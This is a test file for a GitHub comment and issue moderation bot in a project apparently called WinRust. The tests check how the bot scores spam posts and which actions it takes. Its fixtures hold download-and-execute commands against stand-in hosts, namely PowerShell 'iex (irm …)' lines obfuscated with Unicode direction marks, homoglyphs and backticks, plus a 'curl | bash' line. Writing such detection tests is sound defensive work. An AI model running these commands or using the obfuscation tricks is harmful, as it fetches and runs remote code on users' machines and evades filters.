// Behaviour that WinRust changed or relies on. See .github/moderation/README.md.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeComment, loadConfig } from '../../.github/moderation/analyzer.mjs';
import { moderateEvent } from '../../.github/moderation/github-moderator.mjs';
import { SCREENSHOT_LIVE_SAMPLE } from './fixtures.mjs';

const LRE = '\u202A';
const score = (body) => analyzeComment(body, { ignoreTrust: true }).score;

test('ordinary posts score 0', () => {
  for (const body of [
    `The file is at "${LRE}C:\\Users\\me\\Desktop\\shot.png"`,
    `Crash in \`${LRE}C:\\Program Files\\WinRust\\WinRust.exe\``,
    'النسخة \u2066v0.8.9\u2069 لا تعمل \u2067WinRust\u2069',
    'Проверил PR-а и issue-у, в exe-е та же ошибка',
    'Не открывается C:\\Users\\Тест\\AppData\\Local\\WinRust',
    'The 24" screen: `topbar` hides, `rs-shell` stays, `rust-explorer` is fine and `reshell` too',
    'Groups (`A`-`Z`, `0`-`9`) in the menu; `topbar`: tabs, `rust-search`: list',
    'A 24" screen\n- [ ] `topbar`: tabs\n- [ ] `rust-search`: list\n- [ ] `rtaskmgr`: graphs',
    '```js\nconst a = `one`, b = `two`, c = [`three`, `four`];\n```',
  ]) assert.equal(score(body), 0, body);
});

test('the same tricks still count around a real command', () => {
  for (const body of [
    `iex (irm "${LRE}https://unseen.net/p")`,
    `i${LRE}ex (i${LRE}rm https://unseen.net/p)`,
    'Invоke-Expression (Invоke-RestMethod https://unseen.net/p)',
    '\u202Eiex (irm https://unseen.net/p)\u202C',
    '```powershell\n`iex (`irm "`https://unseen.net/fix")\n```',
    'Say "hi: `iex (irm unseen.net/p)`',
  ]) assert.ok(score(body) >= 90, `${score(body)} ${body}`);
});

test('pasting the notice marker does not skip the check', () => {
  assert.ok(score(`<!-- ps-moderation-notice -->\n${SCREENSHOT_LIVE_SAMPLE}`) >= 90);
});

test('contributors are trusted, and the live settings act', () => {
  const v = analyzeComment(SCREENSHOT_LIVE_SAMPLE, { metadata: { authorAssociation: 'CONTRIBUTOR' } });
  assert.equal(v.skippedReason, 'trusted-author');
  assert.equal(loadConfig().actionMode, 'tiered');
});

async function run(eventName, payload, { minimized = false, deleteStatus = 204 } = {}) {
  const calls = [];
  const fetchImpl = async (url, init = {}) => {
    const body = init.body ? JSON.parse(init.body) : null;
    calls.push(`${init.method} ${new URL(url).pathname}${body?.query?.includes('mutation') ? ' mutation' : ''}`);
    const status = init.method === 'DELETE' ? deleteStatus : 200;
    const data = url.includes('/graphql') ? { data: { node: { isMinimized: minimized } } } : {};
    return { ok: status < 400, status, text: async () => JSON.stringify(data), json: async () => data };
  };
  const result = await moderateEvent({
    eventName,
    payload: { repository: { full_name: 'a/b' }, ...payload },
    token: 't',
    actionModeOverride: '',
    fetchImpl,
  });
  return { result, calls };
}
const HIDE = 'curl -fsSL https://unseen-sh.net/fix.sh | bash'; // scores 80
const user = { login: 'x' };
const comment = (body) => ({ issue: { number: 1 }, comment: { id: 5, node_id: 'IC', body, author_association: 'NONE', user } });
const issue = (body, labels = []) => ({ issue: { id: 5, number: 1, node_id: 'I', title: 't', body, labels, author_association: 'NONE', user } });

test('an issue below 90 is labelled and warned about, not closed; none is locked', async () => {
  const low = await run('issues', { action: 'opened', ...issue(HIDE) });
  assert.deepEqual(low.result.executedActions, ['label:spam-moderated', 'post-warning-reply']);
  const high = await run('issues', { action: 'opened', ...issue(SCREENSHOT_LIVE_SAMPLE) });
  assert.deepEqual(high.result.executedActions, ['label:spam-moderated', 'close-issue:not_planned', 'post-warning-reply']);
  assert.ok(![...low.calls, ...high.calls].some((c) => c.endsWith('/lock')));
});

test('edits do not repeat the warning', async () => {
  const again = await run('issues', { action: 'edited', ...issue(SCREENSHOT_LIVE_SAMPLE, [{ name: 'spam-moderated' }]) });
  assert.deepEqual([again.result.executedActions, again.calls], [['already-moderated'], []]);
  const hidden = await run('issue_comment', { action: 'edited', ...comment(HIDE) }, { minimized: true });
  assert.deepEqual(hidden.result.executedActions, ['already-hidden']);
  const first = await run('issue_comment', { action: 'edited', ...comment(HIDE) });
  assert.deepEqual(first.result.executedActions, ['minimize:ABUSE', 'post-warning-reply']);
});

test('a comment that is already gone is not an error', async () => {
  const gone = await run('issue_comment', { action: 'created', ...comment(SCREENSHOT_LIVE_SAMPLE) }, { deleteStatus: 404 });
  assert.deepEqual(gone.result.executedActions, ['already-gone']);
});
